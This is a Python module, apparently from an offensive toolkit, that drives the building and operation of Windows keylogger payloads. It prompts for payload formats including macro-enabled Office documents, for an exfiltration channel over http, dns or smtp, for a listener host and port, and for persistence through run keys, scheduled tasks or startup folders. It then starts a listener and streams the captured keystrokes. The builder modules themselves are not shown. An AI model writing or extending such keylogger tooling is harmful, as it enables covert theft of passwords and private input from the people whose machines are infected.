import os, subprocess
from core import cleanup as Cleanup
from core.colors import Colors

def _ask(p, d=""):
    try: v = input(Colors.prompt(f"{p} [{d}]> " if d != "" else f"{p}> ")).strip()
    except (KeyboardInterrupt, EOFError): print(); return ""
    return v or str(d)

def run(engine, mode, target):
    if mode == 1:
        b = _build(engine, target)
        if b: Colors.ok(f"payload: {b['path']}")
    elif mode == 2:
        b = _build(engine, target)
        if not b: return
        try:
            from modules import kl_listener, kl_viewer
        except ImportError as ex:
            Colors.warn(f"kl modules missing: {ex}"); return
        try:
            from core import cleanup
            if not cleanup.is_root(): Colors.warn("option 8 requires root"); return
        except Exception: pass
        lst = kl_listener.start(engine, target, b["lhost"], b["lport"], b["exfil"], b["sid"])
        if not lst: Colors.err("listener failed"); return
        print(f"\n[delivery] {b['path']}  exfil={b['exfil']} -> {b['lhost']}:{b['lport']}  sid={b['sid']}\n")
        try:
            kl_viewer.stream(engine, lst, target)
        except KeyboardInterrupt:
            print(); Colors.info("stopping listener")
        finally:
            kl_listener.stop(lst)
    elif mode == 3:
        try:
            from modules import kl_viewer
            kl_viewer.show_saved(engine, target)
        except ImportError as ex:
            Colors.warn(f"kl_viewer missing: {ex}")

def _build(engine, target):
    plat = _ask("platform (windows)", "windows")
    ptype = _ask("payload type (ps1/bat/vbs/exe/scr/msi/xlsm/docm/all)", "ps1")
    exfil = _ask("exfil (http/dns/smtp/local-file)", "http")
    lhost = _ask("lhost", "0.0.0.0")
    lport = int(_ask("lport", "8080") or 8080)
    interval = int(_ask("interval ms", "50") or 50)
    persist = _ask("persistence (none/run-key/sched-task/startup)", "none")
    try:
        from modules import kl_builder
        return kl_builder.build(engine, target, plat, ptype, exfil, lhost, lport, interval, persist, True)
    except ImportError as ex:
        Colors.warn(f"kl_builder missing: {ex}"); return None
